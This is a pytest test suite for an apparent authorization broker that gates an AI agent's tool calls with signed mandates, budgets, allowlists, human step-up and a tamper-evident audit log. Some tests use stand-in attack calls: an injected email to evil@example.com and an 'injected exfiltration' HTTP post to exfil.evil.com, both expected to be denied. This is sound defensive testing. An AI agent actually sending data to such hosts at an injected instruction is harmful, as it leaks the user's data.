"""Test suite for the Warrant MVP. Run: pytest -q"""
import time
import pytest

from warrant import (
    Broker, Grant, Mandate, ToolCall, Decision, new_keypair,
    SpentTokenError, MandateVerificationError, PolicyEngine,
    RuleBasedIntentChecker,
)


def _mandate(sk):
    m = Mandate(
        principal="maya@acme.com",
        agent_id="agent-01",
        task="Book a flight and expense it",
        grants=[
            Grant("flight.search"),
            Grant("payment.charge", constraints={
                "max_amount": 1500, "merchant_categories": ["airline"]}),
            Grant("http.post"),   # granted, but egress still intent-checked
        ],
        budget_ceiling=1500,
        currency="SGD",
        human_in_loop_amount=1000,
        audience_allowlist=["*.airline.com"],
        audience_allow_glob=True,      # wildcards are opt-in as of v0.3
        ttl_seconds=3600,
    )
    return m.sign(sk)


def _broker(principal_pk, issuer_sk):
    return Broker(principal_public_key=principal_pk, issuer_signing_key=issuer_sk)


def test_allows_in_bounds_call_and_issues_token():
    sk, pk = new_keypair()
    isk, _ = new_keypair()
    b = _broker(pk, isk)
    d = b.authorize(_mandate(sk), ToolCall("flight.search", {"to": "NRT"}))
    assert d.decision == Decision.ALLOW
    assert d.token is not None
    assert d.token.claims["tool"] == "flight.search"


def test_denies_ungranted_tool_blocks_injection():
    sk, pk = new_keypair()
    isk, _ = new_keypair()
    b = _broker(pk, isk)
    d = b.authorize(_mandate(sk), ToolCall(
        "email.send", {"target": "evil@example.com"}))
    assert d.decision == Decision.DENY
    assert d.token is None
    assert any("tool_not_granted" in r for r in d.reasons)


def test_intent_checker_blocks_granted_egress_to_bad_target():
    # A mandate with NO audience allowlist, so the policy audience check is
    # skipped and the intent seam is the ONLY thing catching data egress.
    # http.post is granted for the task, but the injected exfiltration to an
    # unrelated target is off-intent -> DENY via the intent checker.
    sk, pk = new_keypair()
    isk, _ = new_keypair()
    b = _broker(pk, isk)
    m = Mandate(
        principal="maya@acme.com", agent_id="agent-01",
        task="Fetch the flight status page", grants=[Grant("http.post")],
        budget_ceiling=0, audience_allowlist=[], ttl_seconds=3600,
    ).sign(sk)
    d = b.authorize(m, ToolCall("http.post", {"target": "https://exfil.evil.com"}))
    assert d.decision == Decision.DENY
    assert any("intent_mismatch" in r for r in d.reasons)


def test_step_up_then_human_approval_allows():
    sk, pk = new_keypair()
    isk, _ = new_keypair()
    b = _broker(pk, isk)
    call = ToolCall("payment.charge", {
        "amount": 1000, "merchant": "checkout.airline.com",
        "merchant_category": "airline"})
    d1 = b.authorize(_mandate(sk), call)
    assert d1.decision == Decision.STEP_UP
    assert d1.token is None
    d2 = b.authorize(_mandate(sk), call, human_approval=True)
    assert d2.decision == Decision.ALLOW
    assert d2.token is not None


def test_budget_ceiling_is_cumulative():
    sk, pk = new_keypair()
    isk, _ = new_keypair()
    b = _broker(pk, isk)
    m = _mandate(sk)
    ok = ToolCall("payment.charge", {
        "amount": 800, "merchant": "a.airline.com", "merchant_category": "airline"})
    assert b.authorize(m, ok).decision == Decision.ALLOW
    # 800 + 800 = 1600 > 1500 ceiling
    d = b.authorize(m, ToolCall("payment.charge", {
        "amount": 800, "merchant": "a.airline.com", "merchant_category": "airline"}))
    assert d.decision == Decision.DENY
    assert any("budget_exceeded" in r for r in d.reasons)


def test_audience_allowlist_enforced():
    sk, pk = new_keypair()
    isk, _ = new_keypair()
    b = _broker(pk, isk)
    d = b.authorize(_mandate(sk), ToolCall("payment.charge", {
        "amount": 100, "merchant": "sketchy.example.com",
        "merchant_category": "airline"}))
    assert d.decision == Decision.DENY
    assert any("audience_not_allowed" in r for r in d.reasons)


def test_per_tool_max_amount_enforced():
    sk, pk = new_keypair()
    isk, _ = new_keypair()
    b = _broker(pk, isk)
    d = b.authorize(_mandate(sk), ToolCall("payment.charge", {
        "amount": 5000, "merchant": "a.airline.com", "merchant_category": "airline"}))
    assert d.decision == Decision.DENY
    assert any("exceeds_tool_max_amount" in r for r in d.reasons)


def test_expired_mandate_denied():
    sk, pk = new_keypair()
    isk, _ = new_keypair()
    b = _broker(pk, isk)
    m = Mandate(
        principal="x", agent_id="a", task="t",
        grants=[Grant("flight.search")], budget_ceiling=10,
        ttl_seconds=-1,  # already expired
    ).sign(sk)
    d = b.authorize(m, ToolCall("flight.search"))
    assert d.decision == Decision.DENY
    assert "mandate_expired" in d.reasons


def test_forged_mandate_rejected():
    sk, pk = new_keypair()
    other_sk, _ = new_keypair()
    isk, _ = new_keypair()
    b = _broker(pk, isk)
    forged = _mandate(other_sk)   # signed by the wrong key
    with pytest.raises(MandateVerificationError):
        b.authorize(forged, ToolCall("flight.search"))


def test_capability_token_single_use():
    from warrant import TokenIssuer
    isk, _ = new_keypair()
    issuer = TokenIssuer(isk)
    t = issuer.issue("mnd_1", "flight.book", {}, "airline.com")
    issuer.redeem(t)
    with pytest.raises(SpentTokenError):
        issuer.redeem(t)


def test_audit_chain_detects_tampering():
    sk, pk = new_keypair()
    isk, _ = new_keypair()
    b = _broker(pk, isk)
    b.authorize(_mandate(sk), ToolCall("flight.search"))
    b.authorize(_mandate(sk), ToolCall("email.send", {"target": "e@x.com"}))
    assert b.audit_log.verify() is True
    b.audit_log.entries()[1].decision = "ALLOW"   # attacker rewrites a DENY
    assert b.audit_log.verify() is False


def test_latency_recorded_for_validation_metric():
    sk, pk = new_keypair()
    isk, _ = new_keypair()
    b = _broker(pk, isk)
    d = b.authorize(_mandate(sk), ToolCall("flight.search"))
    assert d.audit.latency_ms >= 0.0
